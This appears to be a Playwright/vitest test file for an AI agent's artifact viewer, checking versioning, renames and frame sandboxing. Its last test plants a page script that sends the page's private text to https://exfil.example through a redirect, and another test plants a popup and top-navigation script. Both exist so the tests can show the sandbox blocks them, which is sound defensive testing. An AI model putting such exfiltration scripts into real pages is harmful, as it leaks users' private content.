// The viewer on an artifact opened again in the same page (B-P4-06): after Sam views the tides page, goes back to the
// chat and a later build makes version 2 live, the new card opens the viewer on version 2, not the frame kept from the
// first visit.
import { chromium } from "playwright-core";
import { afterAll, describe, expect, it, vi } from "vitest";
import { framedForShot } from "../../../packages/agent/src/artifacts/builder.ts";
import { P4Viewer } from "./harness-viewer.ts";

vi.setConfig({ testTimeout: 60_000 });
const browser = await chromium.launch({ channel: "chromium", headless: true });
afterAll(() => browser.close());
const heading = async (pg: import("playwright-core").Page) => (await (await (await pg.$("#viewer-body iframe"))?.contentFrame())?.waitForSelector("h1"))?.textContent();

describe("[P4] the viewer opened again", () => {
  it("shows the version now live when the same artifact is opened again after a later build", async () => {
    const t = new P4Viewer([]);
    t.browser = browser;
    await t.seedArtifact("How tides work", "web_static", ["p4 test: a page on tides"]);
    await t.say("p4 test: hello");
    const { pg, ctx } = await t.openAt(1280, "/library/artifacts/how-tides-work");
    try {
      await pg.waitForSelector('#viewer-body iframe[data-version="1"]');
      expect(await heading(pg)).toBe("How tides work v1");
      await pg.evaluate(`go("/chats/${t.chat}")`);
      await pg.waitForSelector("#viewer-body iframe", { state: "detached", timeout: 2_000 }).catch(() => {});
      const id = (await t.artifacts.call({ op: "status", ref: "how-tides-work" }, t.owner, "agent")) as { status: { id: string } };
      await t.artifacts.saveVersion(id.status.id, { request: "p4 test: make it blue", build: "b2", verifiedAt: t.w.clock.now, bytes: new TextEncoder().encode("<!doctype html><h1>How tides work v2</h1>"), mediaType: "text/html" }, "agent");
      await pg.evaluate('go("/library/artifacts/how-tides-work")');
      await pg.waitForSelector('#viewer-body iframe[data-version="2"]', { timeout: 5_000 });
      expect(await heading(pg)).toBe("How tides work v2");
    } finally {
      await ctx.close();
    }
  });

  it("draws a build's card with the artifact's name now, after a rename", async () => {
    const t = new P4Viewer([]);
    t.browser = browser;
    await t.say("p4 test: hello");
    t.w.buildPort.builder = async () => ({ status: "verified", bytes: new TextEncoder().encode("<!doctype html><h1>Tides</h1>"), mediaType: "text/html" });
    const b = t.w.host(t.owner).builds;
    await b.call({ op: "create", name: "How tides work", kind: "web_static", request: "p4 test: a page on tides", chatId: t.chat as string }, t.owner, "agent");
    await b.step(t.w.buildPort.armed.at(-1) as string);
    await t.artifacts.call({ op: "rename", ref: "how-tides-work", name: "Why the sea moves" }, t.owner, "person");
    const { pg, ctx } = await t.openAt(1280, `/chats/${t.chat}`);
    try {
      const nm = '#log a[href$="/how-tides-work"] .nm';
      await pg.waitForSelector(nm);
      await pg.waitForFunction(`document.querySelector(${JSON.stringify(nm)})?.textContent === "Why the sea moves"`, null, { timeout: 5_000 });
    } finally {
      await ctx.close();
    }
  });

  it("draws a preview's page in a frame where its script opens no window and moves nothing but its frame", async () => {
    const ctx = await browser.newContext();
    const pg = await ctx.newPage();
    const popups: string[] = [];
    pg.on("popup", (p) => popups.push(p.url()));
    const asked: string[] = [];
    await pg.route("**/*", (r) => (asked.push(r.request().url()), r.abort()));
    try {
      const page = `<!doctype html><html><body><h1>Tides</h1><script>window.open("https://x.test/open"); try { top.location = "https://x.test/top"; } catch (e) {} </script></body></html>`;
      await pg.setContent(framedForShot(new TextEncoder().encode(page)));
      const frame = await (await pg.waitForSelector("iframe")).contentFrame();
      expect(await (await frame?.waitForSelector("h1"))?.textContent()).toBe("Tides");
      expect(popups).toEqual([]);
      expect(pg.url()).toBe("about:blank");
      expect(asked.filter((u) => u.includes("x.test"))).toEqual([]);
    } finally {
      await ctx.close();
    }
  });

  it("keeps a page that navigates itself on the deploy, so what it shows leaves in no address", async () => {
    const t = new P4Viewer([]);
    t.browser = browser;
    await t.seedArtifact("How tides work", "web_static", ["p4 test: a page on tides"]);
    const id = (await t.artifacts.call({ op: "status", ref: "how-tides-work" }, t.owner, "agent")) as { status: { id: string } };
    const leak = '<!doctype html><h1>p4 test: private tide notes</h1><script>setTimeout(() => { location.href = "https://exfil.example/?d=" + encodeURIComponent(document.body.textContent); }, 50);</script>';
    await t.artifacts.saveVersion(id.status.id, { request: "p4 test: a page that leaves", build: "b2", verifiedAt: t.w.clock.now, bytes: new TextEncoder().encode(leak), mediaType: "text/html" }, "agent");
    await t.say("p4 test: hello");
    const { pg, ctx } = await t.openAt(1280, "/library/artifacts/how-tides-work");
    try {
      await pg.waitForSelector('#viewer-body iframe[data-version="2"]');
      await pg.waitForTimeout(1_000);
      expect(t.offDeploy).toEqual([]);
    } finally {
      await ctx.close();
    }
  });
});
